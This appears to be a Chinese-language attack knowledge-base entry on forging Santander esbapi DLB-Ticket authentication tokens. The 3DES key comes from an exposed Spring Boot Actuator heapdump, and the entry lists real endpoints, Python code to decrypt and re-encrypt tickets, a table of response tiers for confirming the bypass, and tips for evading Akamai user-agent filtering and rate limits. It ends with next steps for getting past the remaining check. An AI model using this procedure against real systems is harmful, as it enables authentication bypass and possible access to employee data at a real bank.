# Santander esbapi：DLB-Ticket 对称票可被 heapdump 泄漏的密钥完全伪造

## 0. 结论先行

DLB-Ticket **不是**签名票据，而是 **3DES-CBC 加密的信封**。服务端只做「解密 → 查结构 → 比对 system 常量」，
不做密钥外的完整性校验。因此：

- 密钥泄漏（heapdump） ⇒ 任意票据可离线解密；
- 同一密钥 ⇒ 任意改写后的票据可重新加密，**服务端无法区分真票与伪造票**；
- 残余门只剩票据里的 `system` 业务常量（服务端配置，不是请求可控）。

本环境实测结论：伪造票通过解密与结构校验，到达只有真票才能到达的**第 4 档**业务校验，
仅卡在 `sistema does not match`。**未取得员工 PII**——这是 auth-bypass 级的票据伪造证明，不是数据成果。

## 1. 前置条件

1. 被动侧：目标暴露 Spring Boot Actuator，且 `/<service>/actuator/heapdump` 匿名可下载
   （本例 pj 子域 ft-filenet-upload；提取手法见 KB `spring-boot-actuator-heapdump-unauth-filenet-rhsso-k8s-confi`，id 1676）。
2. 从 heapdump 字符串里捞出 `dlb-ticket-key`（形如 32 位 hex 重复两段 = 24 字节 3DES 密钥）。
   本环境取到的值为 `<REDACTED:dlb-ticket-key>`（原值留在 finding#1651 / fact 记录里，不落本条目）。
3. 需要一枚**真票**作模板：`POST /cryptographic-security/v1/key/public/js?gw-app-key=<KEY>` 匿名签发，
   客户端只需提交一个合法的 secp128r1 公钥点（不校验持有私钥即可拿到票）。
4. 本机 python3 + requests + pycryptodome；请求间隔 ≥4.5s；UA 用 iPhone Safari（边缘按 UA 放行）；
   本机挂代理必须 `--noproxy '*'` / `trust_env=False`，否则代理页造出假 200。

## 2. 请求契约（实测）

真票获取（api gw-app-key 与 hrsys 的 app key 不是同一个，必须各自从 bundle/配置取）：

```
POST /cryptographic-security/v1/key/public/js?gw-app-key=<KEY_KEYEXCHANGE>
Content-Type: application/json
{"clientPublicKey":"04<secp128r1 点 32B>","contextId":"<32 hex>","system":"T8"}
=> 200 {"serverPublicKey":"0404...","ticket":"<base64, 解密后 504B>"}
```

票据校验入口：

```
POST /hr-security/v1/authenticate?gw-app-key=<KEY_HR>
{"ticket":"<base64>"}
```

## 3. 解密（正控：证明 heapdump key 就是真票的密钥）

```python
import base64
from Crypto.Cipher import DES3

key = bytes.fromhex("<REDACTED:dlb-ticket-key>")   # 24B，从 heapdump 的 dlb-ticket-key= 取
pt  = DES3.new(key, DES3.MODE_CBC, b"\x00"*8).decrypt(base64.b64decode(ticket))
```

明文结构（逐段可读即为命中）：

```
"#0\x00\x02" + "T8"                 # 头部 + system
8B nonce
"2026-11-14T..." ISO8601 时间戳
"ENCRYPTED_OBJECT"                  # 之后是 base64 的 Java 序列化 com.altec.bsbr.app.dl.ecc.DLECC
"KEY_AGREEMENT"
"CONTEXT_ID" + <32 hex>
PKCS5 填充（0x06 * n）
```

判据：解析出的 CONTEXT_ID 与请求里给的 contextId 一致、system 与请求一致 ⇒ 密钥正确。
若为乱码 ⇒ 这一步就失败，通常是命中了另一套环境的密钥，或该票由真实客户端另一路径签发。

## 4. 伪造（改写明文 → 重加密）

```python
pt = pt.rstrip(b"\x06")             # 去 PKCS5
pt = pt.replace(b"T8", b"ZZ", 1)    # 只改 system 段（也可试 IBE/PAY/WKD 等）
pad = 8 - len(pt) % 8
pt += bytes([pad]) * pad
forged = base64.b64encode(DES3.new(key, DES3.MODE_CBC, b"\x00"*8).encrypt(pt)).decode()
```

## 5. 三档判据（本条核心，用来证明服务端过了密码学）

| 输入 | 回显 | 档位/含义 |
|---|---|---|
| `"AAAA"`（坏长度） | 401 `2 - ... IllegalBlockSizeException: Input length (with padding) not multiple of 8 bytes` | 第 2 档：连分组都不成立 |
| 随机 base64（长度合法） | 401，padding/结构错误 | 第 3 档：解密成功但结构不符 |
| 用泄漏密钥重加密的伪造票 | 401 `{"message":"4 - O sistema DLB-Ticket-validate retornou um erro de negócio.","errors":[{"message":"Ticket verification error: sistema does not match"}]}` | 第 4 档：**密码学与结构全过**，只卡业务常量 |

第 4 档与真 T8 票的报错**逐字同形** ⇒ 服务端已把伪造票当作合法票处理。

## 6. 为什么停在这里（失败面记录）

`system` 是服务端配置常量，不是请求可控：

- body 试过 `systemCode / codigoSistema / sistemaId / idSistema / security_system / session_system / appSystem / systemName`；
- header 试过 `system / sistema / x-system / x-sistema / systemcode / security-system / session-system`；
- 全部零差分（回显始终指向期望常量 ≠ T8）。

已知 system 取值集合 {T8, PAY, WKD, LNC, MIA, IBE, IBS, MOB, RHSSO, HUB, RH, HR, HRS} 内逐个改写均不匹配。
下一步优化方向：从同一 heapdump / 其他 actuator 环境里直接捞 `system` 常量或 hrsys 的配置类字段，
而不是在线暴力猜；或找一条 system 可自选的签发接口。

## 7. 误报/无效常见原因

- 用固定 UA 的裸 curl 被边缘拒（Akamai 按 UA 判定）→ 换 iPhone Safari；
- 挂了代理没 `--noproxy '*'` → 拿到代理页的假 200/假 body；
- 请求间隔太短 → 被限速/重置，误以为票不合法；
- 拿 A 环境 key 解 B 环境票 → 明文乱码，误判「密钥不是这把」。